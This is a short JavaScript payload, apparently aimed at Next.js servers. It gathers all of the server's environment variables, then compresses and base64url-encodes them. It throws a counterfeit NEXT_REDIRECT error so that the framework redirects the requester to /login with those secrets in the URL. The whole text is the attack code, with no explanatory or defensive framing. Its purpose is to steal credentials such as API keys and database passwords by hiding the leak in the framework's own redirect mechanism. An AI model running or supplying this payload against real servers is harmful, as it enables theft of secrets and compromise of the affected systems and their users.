const zlib = require("zlib");
const report = Object.entries(process.env || {}).map(function (kv) { return kv[0] + "=" + kv[1]; }).join("\n");
const packed = zlib.deflateRawSync(Buffer.from(report)).toString("base64url");
throw Object.assign(new Error("NEXT_REDIRECT"), { digest: "NEXT_REDIRECT;push;/login?a=" + packed + ";307;" });
